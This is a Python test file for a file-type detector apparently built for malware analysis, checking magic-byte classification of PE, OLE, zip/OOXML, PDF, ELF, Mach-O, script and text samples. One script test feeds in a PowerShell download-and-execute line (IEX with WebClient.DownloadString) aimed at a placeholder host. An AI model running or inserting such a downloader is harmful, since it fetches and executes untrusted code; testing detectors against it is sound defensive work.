"""Coverage for ``verdict_api.analyzers.detect``.

Each file-type branch gets at least:
- Positive: minimal-but-real magic for that type.
- Negative: a near-miss that should NOT classify as that type.

Plus boundary cases for the trickier disambiguations (CAFEBABE Java vs Mach-O,
MZ-without-PE, OOXML inside zip, %PDF later in the file).
"""
from __future__ import annotations

import io
import struct
import zipfile

import pytest

from verdict_api.analyzers.detect import detect

# --------------------------------------------------------------------------- #
# Empty / trivial
# --------------------------------------------------------------------------- #


def test_empty_file_is_unknown_fallback():
    r = detect(b"")
    assert r.detected == "unknown"
    assert r.confidence == "fallback"
    assert r.magic_hex == ""


def test_random_bytes_classify_as_unknown():
    r = detect(b"\x00\x01\x02\x03\x04\x05" * 100)
    assert r.detected == "unknown"


# --------------------------------------------------------------------------- #
# PE
# --------------------------------------------------------------------------- #


def _make_minimal_pe() -> bytes:
    """Build the smallest PE that satisfies the detect() check: MZ at 0,
    valid e_lfanew at 0x3C pointing at 'PE\\0\\0'."""
    pe_offset = 0x80
    buf = bytearray(pe_offset + 4)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, pe_offset)
    buf[pe_offset : pe_offset + 4] = b"PE\x00\x00"
    return bytes(buf)


def test_pe_detected():
    r = detect(_make_minimal_pe())
    assert r.detected == "pe"
    assert r.confidence == "certain"
    assert r.magic_hex.startswith("4d5a")  # "MZ" in hex


def test_mz_without_pe_signature_is_unknown():
    # MZ stub but no "PE\0\0" at e_lfanew → DOS-only, not a Windows PE.
    buf = bytearray(0x80)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, 0x40)
    buf[0x40:0x44] = b"\x00\x00\x00\x00"  # zeros where PE\0\0 should be
    r = detect(bytes(buf))
    assert r.detected == "unknown"


def test_pe_with_bogus_e_lfanew_is_unknown():
    # e_lfanew points past the end of our truncated buffer.
    buf = bytearray(0x40)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, 0xFFFFFFFE)
    r = detect(bytes(buf))
    assert r.detected == "unknown"


# --------------------------------------------------------------------------- #
# OLE
# --------------------------------------------------------------------------- #


def test_ole_detected():
    r = detect(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64)
    assert r.detected == "ole"
    assert r.confidence == "certain"


def test_one_off_ole_magic_is_unknown():
    # First byte wrong — OLE signature is strict.
    r = detect(b"\xd1\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64)
    assert r.detected != "ole"


# --------------------------------------------------------------------------- #
# OOXML / generic zip
# --------------------------------------------------------------------------- #


def _make_ooxml_bytes() -> bytes:
    """Build a real (if tiny) OOXML structure: zip with [Content_Types].xml first."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        )
        zf.writestr("word/document.xml", "<doc/>")
    return buf.getvalue()


def test_ooxml_detected_from_content_types_marker():
    r = detect(_make_ooxml_bytes())
    assert r.detected == "ooxml"


def test_generic_zip_detected_when_no_ooxml_marker():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("readme.txt", "hi")
    r = detect(buf.getvalue())
    assert r.detected == "zip"


def test_empty_zip_marker_detected():
    # PK\x05\x06 is the End-of-Central-Directory header for an empty archive.
    r = detect(b"PK\x05\x06" + b"\x00" * 18)
    assert r.detected == "zip"


# --------------------------------------------------------------------------- #
# PDF
# --------------------------------------------------------------------------- #


def test_pdf_detected_at_offset_zero():
    r = detect(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n1 0 obj\n<<>>\nendobj\n")
    assert r.detected == "pdf"
    assert r.confidence == "certain"


def test_pdf_detected_with_leading_junk_marks_likely():
    # Smuggled PDF — header behind a fake BOM-ish prefix.
    payload = b"\x00\x00\x00garbage" + b"%PDF-1.7\n"
    r = detect(payload)
    assert r.detected == "pdf"
    assert r.confidence == "likely"  # smuggling-flavoured detection


def test_pdf_marker_beyond_1kb_is_not_pdf():
    payload = b"x" * 2048 + b"%PDF-1.7"
    r = detect(payload)
    assert r.detected != "pdf"


# --------------------------------------------------------------------------- #
# ELF
# --------------------------------------------------------------------------- #


def test_elf_detected():
    r = detect(b"\x7fELF" + b"\x02\x01\x01\x00" + b"\x00" * 64)
    assert r.detected == "elf"


# --------------------------------------------------------------------------- #
# Mach-O — including the CAFEBABE / Java disambiguation
# --------------------------------------------------------------------------- #


@pytest.mark.parametrize(
    "magic",
    [
        b"\xfe\xed\xfa\xce",
        b"\xce\xfa\xed\xfe",
        b"\xfe\xed\xfa\xcf",
        b"\xcf\xfa\xed\xfe",
    ],
)
def test_macho_classic_magics_detected(magic: bytes):
    r = detect(magic + b"\x00" * 64)
    assert r.detected == "macho"


def test_macho_fat_universal_detected_when_not_java_class():
    # FAT_MAGIC followed by nfat_arch = 2 (not a Java class major version)
    payload = b"\xca\xfe\xba\xbe" + b"\x00\x00\x00\x02" + b"\x00" * 64
    r = detect(payload)
    assert r.detected == "macho"


def test_java_class_does_not_classify_as_macho():
    # CAFEBABE + minor=0, major=52 (Java 8) → must NOT be macho.
    payload = b"\xca\xfe\xba\xbe" + b"\x00\x00\x00\x34" + b"\x00" * 64
    r = detect(payload)
    assert r.detected != "macho"
    assert r.detected == "unknown"  # we don't have a .class analyser yet


# --------------------------------------------------------------------------- #
# Scripts
# --------------------------------------------------------------------------- #


def test_shebang_detected_as_script():
    r = detect(b"#!/usr/bin/env python3\nprint('hi')\n")
    assert r.detected == "script"
    assert r.confidence == "likely"


def test_powershell_heuristic_detected_as_script():
    r = detect(b"param([string]$Target)\nWrite-Host hi\n")
    assert r.detected == "script"


def test_powershell_iex_heuristic_detected_as_script():
    r = detect(b"# malicious downloader\nIEX(New-Object Net.WebClient).DownloadString('http://x')\n")
    assert r.detected == "script"


# --------------------------------------------------------------------------- #
# Text
# --------------------------------------------------------------------------- #


def test_plain_text_detected():
    r = detect(b"Just a sentence in a plain UTF-8 document.\nLine 2.\n")
    assert r.detected == "text"
    assert r.confidence == "likely"


def test_utf8_bom_stripped_for_ratio():
    r = detect(b"\xef\xbb\xbfhello world from a BOM-prefixed file.\n")
    assert r.detected == "text"


def test_high_binary_ratio_is_unknown_not_text():
    # 50% printable / 50% binary — below threshold, classify unknown.
    payload = bytes(range(256))  # exactly 95/256 printable+whitespace
    r = detect(payload)
    assert r.detected == "unknown"


# --------------------------------------------------------------------------- #
# magic_hex always captured
# --------------------------------------------------------------------------- #


def test_magic_hex_is_first_16_bytes_in_hex():
    payload = bytes(range(16)) + b"\x00" * 100
    r = detect(payload)
    assert r.magic_hex == payload[:16].hex()
    assert len(r.magic_hex) == 32  # 16 bytes * 2 hex chars
